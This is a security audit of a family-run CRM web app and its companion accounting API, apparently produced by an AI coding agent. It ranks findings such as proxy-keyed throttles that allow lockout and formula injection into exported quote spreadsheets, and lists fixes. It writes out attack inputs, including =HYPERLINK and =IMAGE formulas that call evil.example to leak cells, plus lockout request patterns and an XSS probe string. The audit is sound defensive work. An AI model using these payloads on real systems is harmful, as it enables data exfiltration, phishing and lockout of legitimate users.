# HTP CRM security audit, 2026-12-05

Scope: `product/htp-crm` (app.py, views.py, store.py, baogia.py, zalo-bot/bot.js, static/sw.js, compose/Dockerfile), the CRM side of the Sổ Thu Chi API, and `context/infrastructure.md`. Static read plus local TestClient probes against a temp DB: `C:\Users\mth97\AppData\Local\Temp\claude\s\201163961222\scratchpad\security\probe.py` and `probe_xlsx.py` in the same folder. The live site and the VPS were not touched.

Auth model: one shared family password gives one HMAC-signed `session` cookie (role `family`, 30 days). All 124 routes were enumerated. 95 call `_guard`. The rest are public on purpose (login, health, PWA files, Zalo verify file, `/yeu-cau` form) or gated by a server-to-server token (`/api/yeu-cau` X-Web-Token, `/fb/webhook` HMAC signature, `/zalo/webhook` ?token, `/bot/*` X-Bot-Token, `/api/thu` X-Thuchi-Token, `/api/no*` token plus no X-Forwarded-For). No route is missing auth.

## Findings, ranked

### 1. HIGH: the throttles are keyed on Caddy's IP, so one stranger can lock the family out and switch off the web lead form (CONFIRMED logic, prod IP behaviour derived from config)
- `app.py:345-351` (login, 5 failures/min) and `app.py:430-444` (`/yeu-cau`, 5 leads/hour) key the bucket on `request.client.host`.
- `Dockerfile:17` runs `uvicorn app:app --host 0.0.0.0 --port 8000` without `--forwarded-allow-ips`. Uvicorn's default trusts X-Forwarded-For only from 127.0.0.1. Caddy connects from its container IP on `caddy_shared`, so every internet visitor gets the same `client.host`: Caddy's. (`_thuchi_gate`, `app.py:3098`, depends on that XFF header reaching the app.)
- Attacker requests:
  - `POST /login password=x`, 5 times a minute, forever. The family's correct password then returns 429 for everyone. Probe A: 5 bad guesses, then the right password, gave **429**.
  - `POST /yeu-cau ten=aa sdt=0900000001 website=` (no auth), 5 times an hour. Every real customer from the ads now gets 429 "Gửi nhiều quá" for the rest of the hour. Each junk lead also creates a lead card and a reminder and pings the Zalo web group. Probe B: 5 junk leads, then a real one, gave **429**.
- **Sổ Thu Chi has the same bug:** `product/htp-thuchi/app.py:493-494` uses the same `client.host` login throttle, and `product/htp-thuchi/Dockerfile:12` has the same uvicorn CMD. The same 5 requests a minute lock the kế toán and the family out of the money book too.
- Impact: the CRM is locked for the family (login) and paid-ad leads are silently lost (`/yeu-cau`). Brute force is also capped globally at about 7,200 guesses a day. The local `.env` password is 7 chars, lowercase and digits only, so it survives that only if it is not a guessable word.
- Minimal fix: add `"--proxy-headers", "--forwarded-allow-ips", "*"` to the Dockerfile CMD. That is safe only because the container is reachable only through Caddy (`expose`, no `ports`). Then `request.client.host` is the real visitor and each throttle is per visitor again. Also use a longer, non-word FAMILY_PASSWORD.

### 2. MEDIUM: Excel formula injection from the public form into the báo giá xlsx (CONFIRMED)
- Probe (`scratchpad/security/probe_xlsx.py`): an unauthenticated `/yeu-cau` lead, then `create_quote`, then `GET /bao-gia/{id}/xuat`. Cell `B12` came out with `data_type f`, value `=HYPERLINK("HTTP://EVIL.EXAMPLE/","XEM")` (the name, upper-cased but still live). Cell `B13`, `=IMAGE("http://evil.example/x")`, came from `khu_vuc` (the address).
- `baogia.py:442-445` writes `customer_name` and `customer.address` into cells through `put()` (`baogia.py:373`, `c.value = value`). openpyxl stores any string that starts with `=` as a formula.
- Attacker request: `POST /yeu-cau ten==HYPERLINK("http://evil.example/?"&B9,"Bấm xem") sdt=0900000002 khu_vuc==IMAGE("http://evil.example/x")`. If the family builds a báo giá for that lead and exports the xlsx, the cell is a live formula when opened in Excel or Google Sheets. Sheets fetches IMAGE/IMPORTXML URLs on open and can leak cells; Excel offers a phishing link.
- Minimal fix: in `put()`, prefix `'` when `isinstance(value, str) and value[:1] in "=+-@"`. Or store user text with `cell.data_type = "s"`.

### 3. MEDIUM: logout does not end the session, and a cookie lives 30 days (CONFIRMED)
- `app.py:359-363` only deletes the cookie in that browser. `_unsign` (`app.py:211`) has no server-side state.
- Attacker: anyone who copies the `session` cookie once (a shared phone, a worker's phone, a browser sync) stays logged in for 30 days. Logging out does nothing to that copy. Probe D: the old cookie returned **200** on `/` after `/logout`.
- Fix: put a `v` (session version) in the payload and compare it with an env or DB value. Bumping it logs everyone out. Rotating `SESSION_SECRET` does that today, so document it as the "lost phone" runbook step.

### 4. LOW-MEDIUM: no security headers, and the cookie's `Secure` flag depends on prod `.env` (SUSPECTED)
- Probe E: there is no CSP, no X-Frame-Options/`frame-ancestors`, no `X-Content-Type-Options`, no HSTS (Caddy does not add HSTS by default). `SameSite=Lax` already blocks cross-site CSRF and cross-site framing with the cookie. The remaining exposure is same-site: `hungthanhphat.vn` on Vercel and `thuchi.hungthanhphat.vn` count as the same site, so an XSS on either could POST to the CRM with the cookie.
- The local `.env` sets `COOKIE_INSECURE` to a truthy value, which drops `Secure` (`app.py:51`). If prod `.env` was copied from local, the cookie also goes over the first plain `http://` request.
- Fix: in the Caddy site block, `header { Strict-Transport-Security "max-age=31536000" X-Frame-Options DENY X-Content-Type-Options nosniff }`. Confirm that `COOKIE_INSECURE` is absent in `/opt/htp-crm/.env`.

### 5. LOW: `/zalo/webhook` token is in the query string and compared with `!=` (CONFIRMED by reading)
- `app.py:2524-2525`. The token lands in Caddy access logs and is compared in non-constant time. It can only append rows to the Zalo event log (`store.log_zalo_event`).
- Fix: `secrets.compare_digest(...)`. Keep it out of logged URLs if Zalo allows a header.

### 6. LOW: `/api/leads/media/{id}` serves whatever path and MIME the DB row holds (SUSPECTED, not exploitable today)
- `app.py:727-738` sends `FileResponse(media_local_path, media_type=media_mime)`. The only writer today is `store.ingest_inbound_lead` (`store.py:3075`), and no live route passes it media from an outside party. If a future webhook stores a sender's MIME (`text/html`) or a path, this becomes stored XSS or a file read on the CRM origin.
- Fix when that happens: allow only `image/jpeg|png|webp`, and resolve the path under a media dir.

## Checked and clean
- **XSS:** `views.esc` is `html.escape` (escapes quotes). Probe C put `"><svg onload=…></script><script>…` into every `/yeu-cau` and `/api/yeu-cau` field, utm included, then fetched all 182 GET pages (every `{id}` filled with real ids). **0 unescaped hits.** The only on* handler with interpolation (`views.py:451`) takes an int. The `json.dumps` in `<script>` (`views.py:2754-2757`) holds family-entered line items only (self-XSS at worst).
- **SQLi:** every f-string SQL in `store.py` interpolates fixed column or table whitelists (`store.py:509-683, 934, 973, 983, 2244, 2901`). Values are always `?`-bound.
- **CSRF:** every write is a POST. There are no state-changing GETs (scanned all GET bodies for `store.` writes). The session cookie is `SameSite=Lax`.
- **IDOR / share links:** there are no public document or share routes. PDF, VietQR, hợp đồng and xlsx are all behind `_guard`. With a single family role, ids are not an access boundary.
- **Upload / traversal / SSRF:** no `UploadFile`. The Zalo verify file is a hardcoded string. `next=` redirects go through `_safe_next`.
- **Secrets:** `.env` is gitignored and never committed (`git log --all` is empty for it). `git grep` for token patterns found only a dummy in `tests_smoke_messenger.py:98`.
- **Thu Chi API:** `/api/thu` is token-only (read-only money-in) and is reachable through Caddy if the token leaks. `/api/no` and `/api/no/tra` also refuse anything carrying X-Forwarded-For, so they work only inside the Docker network.
- **Zalo bot sidecars** (`bot.js:371-570`): HTTP on 8100, `expose` only (no Caddy route), every handler checks `X-Bot-Token` (plain `!==`, low).
- **Service worker:** caches only `/static/*`. Pages are network-only with an offline fallback, so no private page is cached on a shared phone.
